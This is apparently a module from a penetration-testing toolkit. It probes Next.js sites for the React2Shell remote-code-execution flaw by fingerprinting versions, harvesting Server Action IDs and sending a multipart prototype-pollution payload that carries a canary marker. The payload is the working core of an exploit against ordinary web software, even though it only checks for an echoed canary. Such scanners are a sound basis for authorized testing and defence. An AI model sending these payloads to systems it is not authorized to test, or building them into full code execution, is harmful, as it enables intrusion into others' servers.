#!/usr/bin/env python3
"""nextjs_rce.py - React2Shell (CVE-2025-55182 / CVE-2025-66478) version + canary probe"""
import re, uuid, requests

try:
    from modules._differential import probe_reachable, unreachable_report
except ImportError:  # direct execution from modules/
    from _differential import probe_reachable, unreachable_report
requests.packages.urllib3.disable_warnings()
FINDINGS = []

def finding(severity, title, url, detail="", evidence=""):
    f = {"module": "nextjs_rce", "severity": severity, "title": title,
         "url": url, "detail": detail, "evidence": evidence[:500]}
    FINDINGS.append(f)
    color = {"CRITICAL": "\033[1;31m", "HIGH": "\033[0;31m",
             "MEDIUM": "\033[0;33m", "LOW": "\033[0;34m"}.get(severity, "")
    print(f"{color}[{severity}]\033[0m {title}")
    print(f"   {url}")
    if evidence:
        print(f"   {evidence[:180]}")

VULN_NEXT_PREFIXES = ("15.0.", "15.1.", "15.2.", "15.3.", "15.4.", "15.5.",
                     "16.0.")

def detect_nextjs(base_url, session):
    info = {"is_next": False, "build_id": None, "action_ids": []}
    try:
        r = session.get(base_url, verify=False, timeout=10)
    except Exception:
        return info
    if "/_next/static/" in r.text or "__NEXT_DATA__" in r.text:
        info["is_next"] = True
    m = re.search(r'/_next/static/([A-Za-z0-9_-]+)/_buildManifest\.js', r.text)
    if m:
        info["build_id"] = m.group(1)
    else:
        try:
            b = session.get(base_url.rstrip("/") + "/_next/static/BUILD_ID",
                            verify=False, timeout=6)
            if b.status_code == 200 and re.match(r"^[A-Za-z0-9_-]{8,}$", b.text.strip()):
                info["build_id"] = b.text.strip()
        except Exception:
            pass
    info["action_ids"] = list(set(re.findall(r'["\']([0-9a-f]{40})["\']', r.text)))[:10]
    return info

def version_hint(base_url, session):
    for p in ("/api/version", "/package.json"):
        try:
            r = session.get(base_url.rstrip("/") + p, verify=False, timeout=6)
            m = re.search(r'"next"\s*:\s*"([0-9.]+)"', r.text)
            if m:
                return m.group(1)
        except Exception:
            pass
    return ""

def canary_post(base_url, action_id, session):
    marker = f"r2s-{uuid.uuid4().hex[:12]}"
    url = base_url.rstrip("/") + "/"
    files = {
        "0": (None, '["$K1"]'),
        "1": (None, '{"then":"$1:__proto__:then"}'),
        "2": (None, '{"status":"resolved_model","reason":0,"_response":'
                    '{"_prefix":"' + marker + '","_chunks":""}}'),
    }
    headers = {"Next-Action": action_id, "Accept": "text/x-component",
               "User-Agent": "Mozilla/5.0 (Pentest; RedTeam/1.0)"}
    try:
        r = session.post(url, files=files, headers=headers, verify=False, timeout=10)
        return marker in r.text
    except Exception:
        return False

def run(targets, auth_token=None, **_):
    session = requests.Session()
    session.headers.update({"User-Agent": "Mozilla/5.0 (Pentest; RedTeam/1.0)"})
    if auth_token:
        session.headers["Authorization"] = f"Bearer {auth_token}"
    for base_url in targets:
        ok, reason = probe_reachable(session, base_url)
        if not ok:
            unreachable_report(__name__, base_url, reason)
            continue

        print(f"\033[1;35m[*] React2Shell → {base_url}\033[0m")
        info = detect_nextjs(base_url, session)
        if not info["is_next"]:
            print("   [-] not Next.js — skip")
            continue
        ver = version_hint(base_url, session)
        if ver and ver.startswith(VULN_NEXT_PREFIXES):
            finding("HIGH", f"Next.js {ver} in vulnerable range",
                    base_url, f"build_id={info['build_id']}",
                    "CVE-2025-66478: 15.0.0–15.5.6, 16.0.0–16.0.6")
        for action_id in info["action_ids"][:5]:
            if canary_post(base_url, action_id, session):
                finding("CRITICAL", "React2Shell canary reflected",
                        base_url, f"Action ID: {action_id}",
                        "Multipart Server Action payload echoed the canary.")
    return FINDINGS
